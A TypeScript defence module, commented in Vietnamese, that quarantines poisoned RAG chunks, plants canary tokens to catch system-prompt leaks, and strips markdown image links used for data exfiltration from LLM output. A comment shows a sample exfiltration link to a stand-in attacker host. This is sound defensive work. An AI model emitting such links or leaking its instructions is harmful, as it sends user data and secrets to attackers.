import { randomBytes } from "node:crypto";
import type { ActionVerdict, PiiEntityMatch, RiskLevel } from "../../../contracts/types";
import { redactPiiForLlm } from "./pii-masking";
import { scanPromptInjectionBaseline } from "./prompt-guard";

/**
 * Phòng thủ tầng sâu cho AI Enterprise (OWASP Top 10 for LLM 2025/2026):
 *  1. Indirect RAG Context Sanitizer (LLM01): Quét và cách ly tài liệu RAG bị đầu độc (RAG Poisoning).
 *  2. Canary Token Generator & Leak Detector (LLM07): Phát hiện rò rỉ System Prompt bằng bẫy Canary ẩn.
 *  3. Output Guard (LLM02 / LLM06): Chặn rò rỉ PII/API Key ở đầu ra và chặn tấn công Markdown Image Exfiltration.
 */

export interface RagChunkInput {
  id: string;
  content: string;
  source?: string;
}

export interface SanitizedRagBatch {
  safeChunks: RagChunkInput[];
  quarantinedChunks: { id: string; reason: string; riskScore: number }[];
}

export function sanitizeRagContextChunks(chunks: readonly RagChunkInput[]): SanitizedRagBatch {
  const safeChunks: RagChunkInput[] = [];
  const quarantinedChunks: { id: string; reason: string; riskScore: number }[] = [];

  for (const chunk of chunks) {
    const scan = scanPromptInjectionBaseline(chunk.content);
    if (scan.verdict === "BLOCK" || scan.riskScore >= 50) {
      quarantinedChunks.push({
        id: chunk.id,
        reason: `RAG Poisoning detected (${scan.attackType}: ${scan.matchedRules.join(", ")})`,
        riskScore: scan.riskScore,
      });
    } else {
      const redacted = redactPiiForLlm(chunk.content);
      safeChunks.push({ ...chunk, content: redacted.sanitizedText });
    }
  }

  return { safeChunks, quarantinedChunks };
}

export function generateCanaryToken(prefix = "CANARY-AID2026"): string {
  return `${prefix}-${randomBytes(6).toString("hex").toUpperCase()}`;
}

/** Mẫu Markdown Image Exfiltration: ![alt](https://attacker.com/steal?data=...) */
const MARKDOWN_EXFIL_RE = /!\[[^\]]*\]\(\s*https?:\/\/[^\s)]+\)/gi;

export interface LlmOutputInspection {
  verdict: ActionVerdict;
  riskLevel: RiskLevel;
  canaryLeaked: boolean;
  markdownExfilBlocked: boolean;
  piiRedactedInOutput: PiiEntityMatch[];
  safeOutputText: string;
}

export function inspectLlmOutputSafety(rawOutput: string, activeCanaryToken?: string): LlmOutputInspection {
  const canaryLeaked = Boolean(activeCanaryToken && rawOutput.includes(activeCanaryToken));
  if (canaryLeaked) {
    return {
      verdict: "BLOCK",
      riskLevel: "CRITICAL",
      canaryLeaked: true,
      markdownExfilBlocked: false,
      piiRedactedInOutput: [],
      safeOutputText: "[BLOCKED BY AI DEFENSE] Phát hiện nỗ lực trích xuất chỉ thị hệ thống (System Prompt Canary Leak).",
    };
  }

  let working = rawOutput;
  let markdownExfilBlocked = false;
  if (MARKDOWN_EXFIL_RE.test(working)) {
    markdownExfilBlocked = true;
    working = working.replace(MARKDOWN_EXFIL_RE, "[BLOCKED_EXTERNAL_IMAGE_EXFILTRATION]");
  }

  const pii = redactPiiForLlm(working);
  const hasViolation = markdownExfilBlocked || pii.entities.length > 0;

  return {
    verdict: markdownExfilBlocked ? "SANITIZE" : pii.entities.length > 0 ? "SANITIZE" : "ALLOW",
    riskLevel: markdownExfilBlocked ? "HIGH" : pii.entities.length > 0 ? "MEDIUM" : "LOW",
    canaryLeaked: false,
    markdownExfilBlocked,
    piiRedactedInOutput: pii.entities,
    safeOutputText: hasViolation ? pii.sanitizedText : rawOutput,
  };
}
